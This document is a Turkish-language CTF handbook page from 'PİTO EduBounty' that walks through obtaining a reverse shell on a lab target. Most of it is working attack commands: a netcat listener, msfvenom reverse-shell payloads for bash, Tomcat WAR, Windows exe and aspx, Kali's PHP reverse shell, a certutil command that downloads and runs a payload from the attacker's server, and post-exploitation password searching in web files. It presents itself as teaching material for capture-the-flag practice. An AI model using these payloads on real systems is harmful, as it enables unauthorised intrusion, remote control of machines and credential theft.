# Reverse Shell — CTF El Rehberi

Sitede komut çalıştırabiliyorsun veya dosya yükleyebiliyorsun, şimdi makinenin **terminaline** geçmek istiyorsun. Hedef makine senin Kali'ne bağlanır, sen onun terminalini kullanırsın.

> Yalnızca yarışmanın verdiği makinede kullan. **Yalnızca bir dosya okuman gerekiyorsa buna gerek yok**, komut kutusuna `cat /flag.txt` yazman yeter.

Örneklerde Kali `10.0.2.4`, hedef `10.0.2.5`.

## Sırayla yap

- [ ] [1. Kendi IP adresini öğren](#1-kendi-ip-adresini-öğren)
- [ ] [2. Dinlemeye başla](#2-dinlemeye-başla)
- [ ] [3. Bağlantıyı başlat](#3-bağlantıyı-başlat): elindekine göre seç
- [ ] [4. Terminali düzelt](#4-terminali-düzelt)
- [ ] [5. Flag'i al, yetki yükselt](#5-artık-içeridesin-sırada-ne-var)

## Ne görüyorsun?

| Gördüğün | Git |
|---|---|
| Sitede komut çalışıyor (`id` yazınca `uid=33` geldi) | [1](#1-kendi-ip-adresini-öğren) → [2](#2-dinlemeye-başla) → [3.1](#31-linuxta-komut-çalıştırabiliyorum) |
| Siteye dosya yükleyebiliyorum, PHP çalışıyor | [1](#1-kendi-ip-adresini-öğren) → [2](#2-dinlemeye-başla) → [3.2](#32-php-dosyası-yükleyebiliyorum) |
| Tomcat veya WordPress yönetim paneline girdim | [3.3](#33-tomcat), [3.4](#34-wordpress) |
| Hedef Windows | [3.5](#35-windows) |
| `nc` penceresinde hiçbir şey olmuyor | [Bağlantı gelmiyor](#bağlantı-gelmiyor) |
| `$` geldi ama `sudo`, `su`, yön tuşları çalışmıyor | [4](#4-terminali-düzelt) |
| İçerideyim, ne yapacağım? | [5](#5-artık-içeridesin-sırada-ne-var) |

## 1. Kendi IP adresini öğren

```bash
ip a
```

Hedefle aynı ağdaki adresin: hedef `10.0.2.5` ise seninki `10.0.2.` ile başlar. VPN ile bağlandıysan `tun0` satırındaki adres.

## 2. Dinlemeye başla

Yeni bir terminal aç, **açık bırak**:

```bash
nc -lvnp 4444
```

## 3. Bağlantıyı başlat

**En kolayı önce:** Açığın Metasploit modülü varsa reverse shell'i kendisi kurar, bu sayfaya gerek kalmaz → [Linux](VM_Linux.md#51-metasploit-ile-en-kolayı), [Windows](VM_Windows.md#31-metasploit-ile)

| Elindeki | Git |
|---|---|
| Sitede **komut** çalıştırabiliyorum (Linux) | [3.1](#31-linuxta-komut-çalıştırabiliyorum) |
| Siteye **PHP** dosyası yükleyebiliyorum | [3.2](#32-php-dosyası-yükleyebiliyorum) |
| Tomcat yönetim paneline girdim | [3.3](#33-tomcat) |
| WordPress yönetici parolasını buldum | [3.4](#34-wordpress) |
| Hedef **Windows** | [3.5](#35-windows) |

### 3.1. Linux'ta komut çalıştırabiliyorum

Komutu senin yerine hazırlatan iki yol:

**İnternet varsa:** [revshells.com](https://www.revshells.com/) → IP ve kapıyı yaz → listeden `Bash -i` seç, kopyala. Olmazsa sırayla `nc mkfifo`, `Python3`, `PHP`.

**İnternet yoksa** Kali üretir:

```bash
msfvenom -p cmd/unix/reverse_bash LHOST=10.0.2.4 LPORT=4444 -f raw
```

Çıkan satırı kopyala, komut çalıştırdığın yere yapıştır. Çalışmazsa `reverse_bash` yerine `reverse_python` veya `reverse_netcat` yaz, yeniden üret.

> **En sık hata:** Satırdaki `&` ve boşluk adres çubuğunda bozulur. Satırı önce CyberChef `URL Encode` ile çevir (**"Encode all special chars"** işaretli), sonra yapıştır.

### 3.2. PHP dosyası yükleyebiliyorum

Kali'de hazır dosya vardır. İçine kendi adresini yaz, yükle, tarayıcıda aç:

```bash
cp /usr/share/webshells/php/php-reverse-shell.php shell.php
nano shell.php
```

`nano` içinde `CHANGE THIS` yazan iki satırı değiştir: `$ip = '10.0.2.4';` ve `$port = 4444;` → `Ctrl+X`, `Y`, `Enter`.

Dosya yoksa: `sudo apt install webshells`. Yükleme engelleniyorsa: [Web rehberi, dosya yükleme](Web.md#10-dosya-yükleme)

### 3.3. Tomcat

En kolayı Metasploit: `search tomcat_mgr_upload`. Elle:

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.0.2.4 LPORT=4444 -f war -o shell.war
```

`http://10.0.2.5:8080/manager/html` → `WAR file to deploy` → dosyayı seç → `Deploy`. Sonra `http://10.0.2.5:8080/shell/` adresini aç.

### 3.4. WordPress

En kolayı Metasploit: `search wp_admin_shell_upload`, sonra `set USERNAME`, `set PASSWORD`, `set RHOSTS`, `set LHOST`, `run`.

### 3.5. Windows

Program üret:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.0.2.4 LPORT=4444 -f exe -o kabuk.exe
```

**Hedefe gönder:** Kali'de dosyanın klasöründe `python3 -m http.server 8000` aç. Hedefte komut çalıştırdığın yere sırayla:

```text
certutil -urlcache -f http://10.0.2.4:8000/kabuk.exe C:\Windows\Temp\kabuk.exe
C:\Windows\Temp\kabuk.exe
```

Site `.aspx` çalıştırıyorsa (IIS) ve dosya yükleyebiliyorsan: `-f exe -o kabuk.exe` yerine `-f aspx -o kabuk.aspx` yaz, yükle, tarayıcıda aç.

`This version is not compatible` derse makine 32 bit'tir: `windows/x64/shell_reverse_tcp` yerine `windows/shell_reverse_tcp` yaz.

## 4. Terminali düzelt

Bağlantı gelince `nc` penceresinde `$` veya `C:\>` görürsün. Emin olmak için `whoami` yaz.

Linux'ta `sudo`, `su` ve yön tuşlarının çalışması için:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

`python3` yoksa `python` yaz, o da yoksa: `script -qc /bin/bash /dev/null`

**Daha da rahatı** (`Ctrl+C` bağlantıyı koparmasın diye):

1. `Ctrl+Z` bas.
2. `stty raw -echo; fg` yaz, `Enter`'a iki kez bas.
3. `export TERM=xterm` yaz.

## 5. Artık içeridesin, sırada ne var?

```bash
whoami
ls -la /home/*
find / -name '*flag*' -o -name 'user.txt' 2>/dev/null
```

`www-data` kullanıcısıysan yetkin azdır. Önce sitenin ayar dosyalarında parola ara, o parola SSH'de de çalışabilir:

```bash
grep -riE 'password|passwd|parola' /var/www 2>/dev/null | head -30
```

Sonra yönetici ol → [Linux: root ol](VM_Linux.md#6-root-ol) · [Windows: Administrator ol](VM_Windows.md#5-administrator-ol)

## Bağlantı gelmiyor

- [ ] `nc -lvnp 4444` hâlâ açık mı?
- [ ] Komuttaki IP **benim** adresim mi, hedefin adresi mi? Benimki olmalı.
- [ ] Kapı numarası iki yerde de aynı mı?
- [ ] Hedef bana ulaşıyor mu? Hedefte `ping -c 2 10.0.2.4` çalıştırdım.
- [ ] Özel karakterleri URL Encode yaptım.
- [ ] Başka kapı denedim: `443` veya `80` (`sudo nc -lvnp 443`). Güvenlik duvarı `4444`'ü engelliyor olabilir.
- [ ] Başka tür denedim: `bash` olmadıysa `python`, `netcat`, `php`.
- [ ] Bağlantı gelip hemen kapanıyorsa dosyayı veya komutu yeniden çalıştırdım, sonra başka tür denedim.
- [ ] VirtualBox'ta iki makine de aynı `NAT Network` içinde.

> PİTO EduBounty — CTF El Rehberi. Terminal komutları Kali Linux için hazırlanmıştır.
